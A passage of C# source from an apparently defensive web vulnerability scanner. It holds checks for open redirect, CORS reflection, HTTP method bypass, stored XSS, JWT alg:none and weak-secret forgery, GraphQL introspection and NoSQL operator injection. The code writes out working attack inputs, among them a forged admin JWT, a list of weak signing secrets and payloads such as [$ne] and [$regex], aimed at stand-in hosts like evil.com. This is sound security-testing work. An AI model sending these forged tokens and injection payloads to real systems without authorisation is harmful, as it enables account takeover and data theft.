                                    CvssScore = 10.0, CweId = "CWE-78", Confidence = 1.0
                                });
                                break;
                            }
                        }
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" Command injection scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(tasks);
            return findings.ToList();
        }

        // ── Subdomain Takeover ───────────────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForSubdomainTakeoverAsync(ScanTarget target, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new List<VulnerabilityReport>();
            if (target.InScopeDomains.Count == 0) return findings;

            // Common signatures of unregistered third-party services
            var takeoverSignatures = new Dictionary<string, string>
            {
                { "github", "There isn't a GitHub Pages site here." },
                { "s3", "NoSuchBucket" },
                { "heroku", "No such app" },
                { "azure", "404 Web Site not found" },
                { "shopify", "Sorry, this shop is currently unavailable." }
            };

            foreach (var domain in target.InScopeDomains)
            {
                try
                {
                    var response = await _httpClient.GetAsync($"http://{domain}", ct);
                    if (response == null) continue;
                    var body = await response.Content.ReadAsStringAsync(ct);

                    foreach (var sig in takeoverSignatures)
                    {
                        if (body.Contains(sig.Value))
                        {
                            findings.Add(new VulnerabilityReport
                            {
                                Id = Interlocked.Increment(ref _findingIdCounter), Severity = SeverityLevel.High,
                                Category = VulnCategory.SubdomainTakeover, Title = $"Subdomain Takeover ({sig.Key})",
                                AffectedPath = domain, HttpMethod = "GET", Evidence = $"Found signature: {sig.Value}",
                                Remediation = "Remove the DNS record pointing to the abandoned third-party service.",
                                CvssScore = 7.5, CweId = "CWE-400", Confidence = 0.9
                            });
                        }
                    }
                }
                catch { /* Ignore network errors */ }
            }
            return findings;
        }

        // ── Open Redirect Detection ──────────────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForOpenRedirectAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            var sem = new SemaphoreSlim(10, 10);
            var evilDomain = "evil-hkcube-test.com";
            var evilUrl = $"https://{evilDomain}";

            var redirectParamNames = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
            {
                "url", "redirect", "next", "return", "goto", "dest", "redir",
                "target", "continue", "link", "returnurl", "redirect_uri",
                "return_to", "returnto", "forward", "ref", "out"
            };

            var urlsWithParams = urls.Where(u => u.Contains("?")).ToList();
            _log?.Invoke("SCANNING:", $" Open Redirect — testing {urlsWithParams.Count} URL(s)...", "#2ecc71");

            var tasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return;
                    var queryParams = ParseQueryString(uri.Query);
                    string baseUrl = uri.GetLeftPart(UriPartial.Path);

                    foreach (var paramName in queryParams.Keys.ToList())
                    {
                        if (!redirectParamNames.Any(rp => paramName.Contains(rp, StringComparison.OrdinalIgnoreCase))) continue;

                        var testParams = new Dictionary<string, string>(queryParams, StringComparer.OrdinalIgnoreCase);
                        testParams[paramName] = evilUrl;
                        string testUrl = baseUrl + "?" + BuildQueryString(testParams);

                        using var resp = await _httpClient.GetNoRedirectAsync(testUrl, ct);
                        if (resp == null) continue;

                        int status = (int)resp.StatusCode;
                        if ((status == 301 || status == 302 || status == 303 || status == 307 || status == 308) && resp.Headers.Location != null)
                        {
                            string location = resp.Headers.Location.ToString();
                            if (location.Contains(evilDomain, StringComparison.OrdinalIgnoreCase))
                            {
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter),
                                    Severity = SeverityLevel.High,
                                    Category = VulnCategory.OpenRedirect,
                                    Title = $"Open Redirect via '{paramName}'",
                                    Description = $"Parameter '{paramName}' accepts external URLs and redirects users to attacker-controlled domains. Attackers can craft phishing links using the trusted domain.",
                                    AffectedPath = testUrl, HttpMethod = "GET", VulnerableParameter = paramName,
                                    Evidence = $"Injected: {evilUrl} → Redirect Location: {location}",
                                    Remediation = "Validate redirect URLs against an allowlist of trusted domains. Never redirect to user-supplied URLs without validation.",
                                    CvssScore = 6.1, CweId = "CWE-601", Confidence = 0.9
                                });
                                break;
                            }
                        }
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" Open redirect scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(tasks);
            return findings.ToList();
        }

        // ── CORS Misconfiguration Detection ──────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForCorsMisconfigAsync(
            ScanTarget target, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new List<VulnerabilityReport>();
            _log?.Invoke("SCANNING:", " CORS Misconfiguration — testing origin reflection...", "#2ecc71");

            try
            {
                using var request = new HttpRequestMessage(HttpMethod.Get, target.BaseUrl);
                request.Headers.TryAddWithoutValidation("Origin", "https://evil.com");
                request.Headers.TryAddWithoutValidation("User-Agent", "HackingCube/5.0 Security Scanner (authorized testing)");

                using var resp = await _httpClient.SendRawAsync(request, ct);
                if (resp == null) return findings;

                bool originReflected = false;
                bool wildcardOrigin = false;
                bool credentialsAllowed = false;

                if (resp.Headers.TryGetValues("Access-Control-Allow-Origin", out var acoValues))
                {
                    string aco = string.Join(", ", acoValues);
                    originReflected = aco.Contains("evil.com", StringComparison.OrdinalIgnoreCase);
                    wildcardOrigin = aco.Trim() == "*";
                }

                if (resp.Headers.TryGetValues("Access-Control-Allow-Credentials", out var accValues))
                {
                    credentialsAllowed = string.Join(", ", accValues).Contains("true", StringComparison.OrdinalIgnoreCase);
                }

                if (originReflected)
                {
                    findings.Add(new VulnerabilityReport
                    {
                        Id = Interlocked.Increment(ref _findingIdCounter),
                        Severity = credentialsAllowed ? SeverityLevel.Critical : SeverityLevel.High,
                        Category = VulnCategory.CorsMisconfiguration,
                        Title = credentialsAllowed
                            ? "Critical CORS: Origin Reflected with Credentials"
                            : "CORS Misconfiguration: Origin Reflected",
                        Description = credentialsAllowed
                            ? "The server reflects the attacker's Origin header AND allows credentials. Any website can steal authenticated user data via JavaScript."
                            : "The server reflects the attacker's Origin header in Access-Control-Allow-Origin. Cross-origin requests from any domain are accepted.",
                        AffectedPath = target.BaseUrl, HttpMethod = "GET",
                        Evidence = $"Origin: https://evil.com → ACAO: https://evil.com" + (credentialsAllowed ? ", ACAC: true" : ""),
                        Remediation = "Configure CORS to only allow trusted origins. Never reflect arbitrary Origin headers. Avoid using credentials with wildcard origins.",
                        CvssScore = credentialsAllowed ? 9.1 : 7.5,
                        CweId = "CWE-942", Confidence = 1.0
                    });
                }
                else if (wildcardOrigin)
                {
                    findings.Add(new VulnerabilityReport
                    {
                        Id = Interlocked.Increment(ref _findingIdCounter),
                        Severity = SeverityLevel.Medium,
                        Category = VulnCategory.CorsMisconfiguration,
                        Title = "CORS Wildcard Origin (*)",
                        Description = "The server allows requests from any origin (Access-Control-Allow-Origin: *). While less dangerous without credentials, this may expose API data to third-party sites.",
                        AffectedPath = target.BaseUrl, HttpMethod = "GET",
                        Evidence = "ACAO: *",
                        Remediation = "Replace wildcard with specific trusted domains.",
                        CvssScore = 5.3, CweId = "CWE-942", Confidence = 1.0
                    });
                }
            }
            catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
            catch (Exception ex) { _log?.Invoke("WARNING:", $" CORS scan error: {ex.Message}", "#ffcc00"); }

            return findings;
        }

        // ── HTTP Method Tampering Detection ──────────────────────────────────
        public async Task<List<VulnerabilityReport>> ScanForHttpMethodTamperAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            using var sem = new SemaphoreSlim(10, 10);
            var methodsToTest = new[] { HttpMethod.Put, HttpMethod.Delete, HttpMethod.Patch };

            // Test a subset of URLs to avoid excessive requests
            var testUrls = urls.Take(20).ToList();
            _log?.Invoke("SCANNING:", $" HTTP Method Tampering — testing {testUrls.Count} URL(s)...", "#2ecc71");

            var tasks = testUrls.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    // First, establish baseline with GET
                    using var getResp = await _httpClient.GetAsync(url, ct);
                    if (getResp == null) return;
                    int getStatus = (int)getResp.StatusCode;

                    // Only interesting if GET returns 401 or 403
                    if (getStatus != 401 && getStatus != 403) return;

                    foreach (var method in methodsToTest)
                    {
                        ct.ThrowIfCancellationRequested();
                        using var request = new HttpRequestMessage(method, url);
                        request.Headers.TryAddWithoutValidation("User-Agent", "HackingCube/5.0 Security Scanner (authorized testing)");

                        try
                        {
                            using var resp = await _httpClient.SendRawAsync(request, ct);
                            if (resp == null) continue;
                            int status = (int)resp.StatusCode;

                            if (status == 200 || status == 204)
                            {
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter),
                                    Severity = SeverityLevel.High,
                                    Category = VulnCategory.HttpMethodTampering,
                                    Title = $"HTTP Method Bypass via {method.Method}",
                                    Description = $"The endpoint returned {getStatus} for GET but accepted {method.Method} with HTTP {status}. This indicates access control is only enforced for specific HTTP methods, allowing bypass.",
                                    AffectedPath = url, HttpMethod = method.Method,
                                    Evidence = $"GET → HTTP {getStatus} | {method.Method} → HTTP {status}",
                                    Remediation = "Enforce authentication and authorization checks for ALL HTTP methods, not just GET/POST. Use a method whitelist.",
                                    CvssScore = 7.5, CweId = "CWE-284", Confidence = 0.85
                                });
                                break; // One bypass per URL is enough
                            }
                        }
                        catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                        catch { /* Individual method test failure is OK */ }
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" Method tamper scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(tasks);
            return findings.ToList();
        }
        // -- Stored XSS Detection ---------------------------------------------
        public async Task<List<VulnerabilityReport>> ScanForStoredXssAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            string marker = $"hkcube-{Guid.NewGuid():N}";
            string xPayload = $"<div id=\"{marker}\">hkcube</div>";

            _log?.Invoke("SCANNING:", " Stored XSS � injecting unique marker on up to 15 endpoints...", "#2ecc71");

            // Pass 1: Inject the unique marker via GET and POST (throttled)
            var injectionUrls = urls.Where(u => u.Contains('?')).Take(15).ToList();
            using var sem1 = new SemaphoreSlim(10, 10);
            var injectTasks = injectionUrls.Select(url => Task.Run(async () =>
            {
                await sem1.WaitAsync(ct);
                try
                {
                    ct.ThrowIfCancellationRequested();
                    if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return;
                    var qp = ParseQueryString(uri.Query);
                    string basePath = uri.GetLeftPart(UriPartial.Path);
                    foreach (var paramName in qp.Keys.ToList())
                    {
                        var tp = new Dictionary<string, string>(qp) { [paramName] = xPayload };
                        using var _ = await _httpClient.GetAsync(basePath + "?" + BuildQueryString(tp), ct);
                    }
                    var postData = qp.Keys.ToDictionary(k => k, _ => xPayload);
                    using var _post = await _httpClient.PostAsync(basePath, new System.Net.Http.FormUrlEncodedContent(postData), ct);
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch { /* injection errors are non-fatal */ }
                finally { sem1.Release(); }
            }, ct)).ToList();

            await Task.WhenAll(injectTasks);
            ct.ThrowIfCancellationRequested();

            _log?.Invoke("SCANNING:", " Stored XSS � checking up to 30 pages for persisted marker...", "#2ecc71");

            // Pass 2: Check if the unencoded HTML tag appears in any page response
            var checkUrls = urls.Take(30).ToList();
            using var sem2 = new SemaphoreSlim(10, 10);
            var checkTasks = checkUrls.Select(checkUrl => Task.Run(async () =>
            {
                await sem2.WaitAsync(ct);
                try
                {
                    using var resp = await _httpClient.GetAsync(checkUrl, ct);
                    if (resp == null) return;
                    string mediaType = resp.Content.Headers.ContentType?.MediaType ?? "text/html";
                    if (!mediaType.Contains("html", StringComparison.OrdinalIgnoreCase)) return;
                    string body = await resp.Content.ReadAsStringAsync(ct);
                    if (body.Contains($"<div id=\"{marker}\">", StringComparison.OrdinalIgnoreCase))
                    {
                        findings.Add(new VulnerabilityReport
                        {
                            Id = Interlocked.Increment(ref _findingIdCounter),
                            Severity = SeverityLevel.Critical,
                            Category = VulnCategory.CrossSiteScripting,
                            Title = "Stored XSS � Persistent Payload Found",
                            Description = "A unique marker injected into the application was stored server-side and is now being served back in page responses. Any user visiting the infected page will have attacker-controlled content rendered in their browser.",
                            AffectedPath = checkUrl,
                            Evidence = $"Unique marker '{marker}' found in GET response for {checkUrl} after injection.",
                            Remediation = "HTML-encode ALL user input before storing and before rendering. Implement a Content-Security-Policy header.",
                            CvssScore = 9.0, CweId = "CWE-79", Confidence = 0.95
                        });
                    }
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" Stored XSS check error on {checkUrl}: {ex.Message}", "#ffcc00"); }
                finally { sem2.Release(); }
            }, ct));

            await Task.WhenAll(checkTasks);
            return findings.ToList();
        }
        public async Task<List<VulnerabilityReport>> ScanForJwtVulnAsync(ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new List<VulnerabilityReport>();
            try
            {
                using var baseResp = await _httpClient.GetAsync(target.BaseUrl, ct);
                if (baseResp == null) return findings;

                var jwtEndpoints = new[] { "/api/user", "/api/profile", "/api/me", "/api/admin", "/api/auth", "/api/token" };

                foreach (var ep in jwtEndpoints)
                {
                    ct.ThrowIfCancellationRequested();
                    var testUrl = target.BaseUrl.TrimEnd('/') + ep;
                    try
                    {
                        using var unauthReq = new HttpRequestMessage(HttpMethod.Get, testUrl);
                        unauthReq.Headers.TryAddWithoutValidation("User-Agent", "HackingCube/5.0 Security Scanner");
                        using var unauthResp = await _httpClient.SendRawAsync(unauthReq, ct);
                        if (unauthResp == null) continue;
                        int unauthStatus = (int)unauthResp.StatusCode;
                        bool requiresAuth = unauthStatus == 401 || unauthStatus == 403;

                        if (requiresAuth)
                        {
                            string algNoneJwt = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbmlzdHJhdG9yIiwiaWF0IjoxNjk5OTk5OTk5LCJleHAiOjk5OTk5OTk5OTl9.";
                            using var req = new HttpRequestMessage(HttpMethod.Get, testUrl);
                            req.Headers.TryAddWithoutValidation("Authorization", $"Bearer {algNoneJwt}");
                            req.Headers.TryAddWithoutValidation("User-Agent", "HackingCube/5.0 Security Scanner");

                            using var resp = await _httpClient.SendRawAsync(req, ct);
                            if (resp != null && ((int)resp.StatusCode == 200 || (int)resp.StatusCode == 201))
                            {
                                var body = await resp.Content.ReadAsStringAsync(ct);
                                if (body.Length > 20 && !body.Contains("unauthorized", StringComparison.OrdinalIgnoreCase))
                                {
                                    findings.Add(new VulnerabilityReport
                                    {
                                        Id = Interlocked.Increment(ref _findingIdCounter),
                                        Severity = SeverityLevel.Critical,
                                        Category = VulnCategory.JwtVulnerability,
                                        Title = $"JWT Algorithm Confusion (alg:none) on {ep}",
                                        Description = "The protected endpoint accepted a JWT token with algorithm set to 'none', bypassing signature verification entirely.",
                                        AffectedPath = testUrl,
                                        HttpMethod = "GET",
                                        VulnerableParameter = "Authorization Header",
                                        Evidence = $"Unauthenticated GET -> {unauthStatus}; alg:none JWT -> {(int)resp.StatusCode} ({body.Length} bytes).",
                                        Remediation = "Reject JWTs with alg:none. Maintain an explicit allowlist of permitted algorithms (e.g., RS256, HS256 only).",
                                        CvssScore = 9.8, CweId = "CWE-347", Confidence = 0.9
                                    });
                                    _log?.Invoke("CRITICAL:", $" JWT alg:none bypass confirmed on {ep}", "#ff3366");
                                }
                            }

                            var weakSecrets = new[] { "secret", "password", "123456", "jwt_secret", "mysecret", "key", "token", "admin" };
                            foreach (var secret in weakSecrets)
                            {
                                ct.ThrowIfCancellationRequested();
                                string forgedJwt = BuildHs256Jwt(secret);
                                using var weakReq = new HttpRequestMessage(HttpMethod.Get, testUrl);
                                weakReq.Headers.TryAddWithoutValidation("Authorization", $"Bearer {forgedJwt}");
                                weakReq.Headers.TryAddWithoutValidation("User-Agent", "HackingCube/5.0 Security Scanner");
                                using var weakResp = await _httpClient.SendRawAsync(weakReq, ct);
                                if (weakResp != null && ((int)weakResp.StatusCode == 200 || (int)weakResp.StatusCode == 201))
                                {
                                    findings.Add(new VulnerabilityReport
                                    {
                                        Id = Interlocked.Increment(ref _findingIdCounter),
                                        Severity = SeverityLevel.Critical,
                                        Category = VulnCategory.JwtVulnerability,
                                        Title = $"JWT Weak Signing Secret ('{secret}') on {ep}",
                                        Description = $"The endpoint accepted an HS256 JWT forged with the weak dictionary secret '{secret}'.",
                                        AffectedPath = testUrl,
                                        HttpMethod = "GET",
                                        VulnerableParameter = "Authorization Header",
                                        Evidence = $"Unauthenticated GET -> {unauthStatus}; HS256 JWT signed with '{secret}' -> {(int)weakResp.StatusCode}.",
                                        Remediation = "Use a cryptographically random secret of at least 256 bits (32+ bytes) or asymmetric RS256/ES256 keys.",
                                        CvssScore = 9.8, CweId = "CWE-347", Confidence = 0.95
                                    });
                                    _log?.Invoke("CRITICAL:", $" JWT weak secret '{secret}' confirmed on {ep}", "#ff3366");
                                    break;
                                }
                            }
                        }

                        using var probeReq = new HttpRequestMessage(HttpMethod.Get, testUrl);
                        probeReq.Headers.TryAddWithoutValidation("Authorization", "Bearer invalid.jwt.token");
                        probeReq.Headers.TryAddWithoutValidation("User-Agent", "HackingCube/5.0 Security Scanner");
                        using var probeResp = await _httpClient.SendRawAsync(probeReq, ct);
                        if (probeResp != null && (int)probeResp.StatusCode >= 400)
                        {
                            var probeBody = await probeResp.Content.ReadAsStringAsync(ct);
                            if (probeBody.Contains("HS256", StringComparison.Ordinal) ||
                                probeBody.Contains("RS256", StringComparison.Ordinal) ||
                                probeBody.Contains("invalid signature", StringComparison.OrdinalIgnoreCase) ||
                                probeBody.Contains("jwt malformed", StringComparison.OrdinalIgnoreCase))
                            {
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter),
                                    Severity = SeverityLevel.Medium,
                                    Category = VulnCategory.JwtVulnerability,
                                    Title = $"JWT Implementation Details in Error Response on {ep}",
                                    Description = "The application reveals JWT algorithm or signature verification internals in error responses.",
                                    AffectedPath = testUrl,
                                    HttpMethod = "GET",
                                    VulnerableParameter = "Authorization Header",
                                    Evidence = $"HTTP {(int)probeResp.StatusCode} error contains JWT internals: '{probeBody.Substring(0, Math.Min(200, probeBody.Length))}'",
                                    Remediation = "Use generic error messages for JWT failures. Never disclose algorithm names or signature details in HTTP responses.",
                                    CvssScore = 5.3, CweId = "CWE-200", Confidence = 0.8
                                });
                            }
                        }
                    }
                    catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                    catch { /* Endpoint doesn't exist, skip */ }
                }
            }
            catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
            catch (Exception ex)
            {
                _log?.Invoke("WARNING:", $" JWT scan error: {ex.Message}", "#ffcc00");
            }
            return findings;
        }

        private static string BuildHs256Jwt(string secret)
        {
            static string Base64Url(byte[] b) =>
                Convert.ToBase64String(b).TrimEnd('=').Replace('+', '-').Replace('/', '_');

            string header = Base64Url(Encoding.UTF8.GetBytes("{\"alg\":\"HS256\",\"typ\":\"JWT\"}"));
            string payload = Base64Url(Encoding.UTF8.GetBytes("{\"sub\":\"admin\",\"role\":\"administrator\",\"iat\":1700000000,\"exp\":9999999999}"));
            string signingInput = $"{header}.{payload}";
            using var hmac = new System.Security.Cryptography.HMACSHA256(Encoding.UTF8.GetBytes(secret));
            string sig = Base64Url(hmac.ComputeHash(Encoding.UTF8.GetBytes(signingInput)));
            return $"{signingInput}.{sig}";
        }

        public async Task<List<VulnerabilityReport>> ScanForGraphQLAsync(ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new List<VulnerabilityReport>();
            try
            {
                var graphqlPaths = new[] { "/graphql", "/api/graphql", "/v1/graphql", "/query", "/gql", "/graphiql", "/api/query", "/graphql/v1" };

                foreach (var path in graphqlPaths)
                {
                    ct.ThrowIfCancellationRequested();
                    var testUrl = target.BaseUrl.TrimEnd('/') + path;
                    bool foundGraphQlOnPath = false;
                    try
                    {
                        var introspectionQuery = "{\"query\":\"{__schema{types{name fields{name}}}}\"}";
                        using var introspectionContent = new StringContent(introspectionQuery, Encoding.UTF8, "application/json");
                        using var introspResp = await _httpClient.PostRawAsync(testUrl, introspectionContent, ct);

                        if (introspResp != null && (int)introspResp.StatusCode == 200)
                        {
                            var body = await introspResp.Content.ReadAsStringAsync(ct);
                            if (body.Contains("\"__schema\"", StringComparison.Ordinal) &&
                                (body.Contains("\"types\"", StringComparison.Ordinal) || body.Contains("\"queryType\"", StringComparison.Ordinal)))
                            {
                                foundGraphQlOnPath = true;
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter),
                                    Severity = SeverityLevel.High,
                                    Category = VulnCategory.GraphQL,
                                    Title = $"GraphQL Introspection Enabled on {path}",
                                    Description = "The GraphQL endpoint has introspection queries enabled. This allows any unauthenticated attacker to enumerate the entire API schema, discovering all types, mutations, queries, and field names.",
                                    AffectedPath = testUrl,
                                    HttpMethod = "POST",
                                    VulnerableParameter = "GraphQL query body",
                                    Evidence = $"Introspection query returned schema data. Response snippet: {body.Substring(0, Math.Min(300, body.Length))}",
                                    Remediation = "Disable introspection in production environments. Use a query allowlist. Configure your GraphQL server to reject __schema and __type queries.",
                                    CvssScore = 7.5, CweId = "CWE-200", Confidence = 0.95
                                });
                                _log?.Invoke("HIGH:", $" GraphQL introspection exposed on {path}", "#ff9900");

                                var batchQuery = "[{\"query\":\"{ __typename }\"},{\"query\":\"{ __typename }\"},{\"query\":\"{ __typename }\"}]";
                                using var batchContent = new StringContent(batchQuery, Encoding.UTF8, "application/json");
                                using var batchResp = await _httpClient.PostRawAsync(testUrl, batchContent, ct);
                                if (batchResp != null && (int)batchResp.StatusCode == 200)
                                {
                                    var batchBody = await batchResp.Content.ReadAsStringAsync(ct);
                                    if (batchBody.TrimStart().StartsWith("[") && batchBody.Contains("\"data\"", StringComparison.Ordinal))
                                    {
                                        findings.Add(new VulnerabilityReport
                                        {
                                            Id = Interlocked.Increment(ref _findingIdCounter),
                                            Severity = SeverityLevel.Medium,
                                            Category = VulnCategory.GraphQL,
                                            Title = $"GraphQL Batching Attack Possible on {path}",
                                            Description = "The GraphQL endpoint accepts batched query arrays. Attackers can bypass rate limiting by sending hundreds of mutations or brute-force attempts inside a single HTTP request.",
                                            AffectedPath = testUrl,
                                            HttpMethod = "POST",
                                            VulnerableParameter = "GraphQL batch array",
                                            Evidence = $"Server accepted JSON array of queries and returned array response: {batchBody.Substring(0, Math.Min(200, batchBody.Length))}",
                                            Remediation = "Disable or limit batched queries. Implement query depth limiting and query complexity analysis.",
                                            CvssScore = 5.3, CweId = "CWE-770", Confidence = 0.9
                                        });
                                    }
                                }
                            }
                        }

                        var getIntrospUrl = testUrl + "?query={__schema{types{name}}}";
                        using var getResp = await _httpClient.GetAsync(getIntrospUrl, ct);
                        if (getResp != null && (int)getResp.StatusCode == 200)
                        {
                            var media = getResp.Content.Headers.ContentType?.MediaType ?? "";
                            var getBody = await getResp.Content.ReadAsStringAsync(ct);
                            if (media.Contains("json", StringComparison.OrdinalIgnoreCase) &&
                                getBody.Contains("\"__schema\"", StringComparison.Ordinal) &&
                                getBody.Contains("\"types\"", StringComparison.Ordinal))
                            {
                                foundGraphQlOnPath = true;
                                findings.Add(new VulnerabilityReport
                                {
                                    Id = Interlocked.Increment(ref _findingIdCounter),
                                    Severity = SeverityLevel.High,
                                    Category = VulnCategory.GraphQL,
                                    Title = $"GraphQL Endpoint Exposed via GET on {path}",
                                    Description = "GraphQL endpoint is accessible via HTTP GET method with inline queries. This enables CSRF attacks and browser-based data exfiltration without requiring a preflight request.",
                                    AffectedPath = getIntrospUrl,
                                    HttpMethod = "GET",
                                    VulnerableParameter = "query parameter",
                                    Evidence = $"GET {getIntrospUrl} returned GraphQL data: {getBody.Substring(0, Math.Min(200, getBody.Length))}",
                                    Remediation = "Restrict GraphQL to POST-only requests. Validate Content-Type header is application/json.",
                                    CvssScore = 6.5, CweId = "CWE-352", Confidence = 0.9
                                });
                            }
                        }
                        if (foundGraphQlOnPath) break;
                    }
                    catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                    catch { /* Endpoint not found, skip */ }
                }
            }
            catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
            catch (Exception ex)
            {
                _log?.Invoke("WARNING:", $" GraphQL scan error: {ex.Message}", "#ffcc00");
            }
            return findings;
        }

        // ── NoSQL Injection (Query & JSON Operator Injection) ─────────────────
        public async Task<List<VulnerabilityReport>> ScanForNoSqlInjectionAsync(
            ScanTarget target, List<string> urls, ScanConfiguration config, CancellationToken ct)
        {
            var findings = new ConcurrentBag<VulnerabilityReport>();
            using var sem = new SemaphoreSlim(10, 10);

            // Part A: Query-string operator injection (e.g. ?user[$ne]=...)
            var urlsWithParams = urls.Where(u => u.Contains('?')).Take(40).ToList();
            var queryTasks = urlsWithParams.Select(url => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    var result = await TestNoSqlQueryAsync(url, ct);
                    if (result != null) findings.Add(result);
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" NoSQL query scan error on {url}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(queryTasks);

            // Part B: JSON POST operator injection on login/API/search endpoints
            var candidatePaths = new[] { "/api/login", "/login", "/api/auth", "/auth/login", "/api/users", "/api/search" };
            var postTargets = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (var p in candidatePaths)
                postTargets.Add(target.BaseUrl.TrimEnd('/') + p);

            foreach (var u in urls)
            {
                if (postTargets.Count >= 15) break;
                if (u.Contains("/api", StringComparison.OrdinalIgnoreCase) ||
                    u.Contains("login", StringComparison.OrdinalIgnoreCase) ||
                    u.Contains("auth", StringComparison.OrdinalIgnoreCase) ||
                    u.Contains("search", StringComparison.OrdinalIgnoreCase))
                {
                    if (Uri.TryCreate(u, UriKind.Absolute, out var pu))
                        postTargets.Add(pu.GetLeftPart(UriPartial.Path));
                }
            }

            var postTasks = postTargets.Select(endpoint => Task.Run(async () =>
            {
                await sem.WaitAsync(ct);
                try
                {
                    var result = await TestNoSqlJsonPostAsync(endpoint, ct);
                    if (result != null) findings.Add(result);
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested) { throw; }
                catch (Exception ex) { _log?.Invoke("WARNING:", $" NoSQL JSON scan error on {endpoint}: {ex.Message}", "#ffcc00"); }
                finally { sem.Release(); }
            }, ct));

            await Task.WhenAll(postTasks);
            return findings.ToList();
        }

        private async Task<VulnerabilityReport?> TestNoSqlQueryAsync(string url, CancellationToken ct)
        {
            if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return null;
            var queryParams = ParseQueryString(uri.Query);
            if (queryParams.Count == 0) return null;
            string baseUrl = uri.GetLeftPart(UriPartial.Path);

            using var baseResp = await _httpClient.GetAsync(url, ct);
            if (baseResp == null) return null;
            string baseBody = await baseResp.Content.ReadAsStringAsync(ct);
            string baseBodyLower = baseBody.ToLowerInvariant();

            const string nomatch = "__hkcube_nomatch_9f3a";

            foreach (string paramName in queryParams.Keys)
            {
                if (string.IsNullOrEmpty(paramName)) continue;

                // Control 1: plain non-matching string
                var ctrlParams = ParseQueryString(uri.Query);
                ctrlParams[paramName] = nomatch;
                using var ctrlResp = await _httpClient.GetAsync(baseUrl + "?" + BuildQueryString(ctrlParams), ct);
                if (ctrlResp == null) continue;
                int ctrlStatus = (int)ctrlResp.StatusCode;
                string ctrlBody = await ctrlResp.Content.ReadAsStringAsync(ct);

                // Control 2: explicit falsy operator [$eq]
                var eqParams = ParseQueryString(uri.Query);
                eqParams.Remove(paramName);
                eqParams[$"{paramName}[$eq]"] = nomatch;
                using var eqResp = await _httpClient.GetAsync(baseUrl + "?" + BuildQueryString(eqParams), ct);
                if (eqResp == null) continue;
                int eqStatus = (int)eqResp.StatusCode;
                string eqBody = await eqResp.Content.ReadAsStringAsync(ct);

                var ops = new[]
                {
                    ("$ne", nomatch),
                    ("$gt", ""),
                    ("$regex", ".*")
                };

                foreach (var (op, val) in ops)
                {
                    var opParams = ParseQueryString(uri.Query);
                    opParams.Remove(paramName);
                    opParams[$"{paramName}[{op}]"] = val;
                    string testUrl = baseUrl + "?" + BuildQueryString(opParams);

                    using var opResp = await _httpClient.GetAsync(testUrl, ct);
                    if (opResp == null) continue;
                    int opStatus = (int)opResp.StatusCode;
                    string opBody = await opResp.Content.ReadAsStringAsync(ct);
                    string opLower = opBody.ToLowerInvariant();

                    // 1. Error-based NoSQL signature
                    string? errSig = NoSqlErrorSignatures.FirstOrDefault(s => opLower.Contains(s) && !baseBodyLower.Contains(s));
                    if (errSig != null)
                    {
                        return new VulnerabilityReport
                        {
                            Id = Interlocked.Increment(ref _findingIdCounter),
                            Severity = SeverityLevel.Critical,
                            Category = VulnCategory.NoSqlInjection,
                            Title = $"NoSQL Injection (Error-Based) in '{paramName}'",
                            Description = $"Query operator '{paramName}[{op}]' triggered database error signature '{errSig}'.",
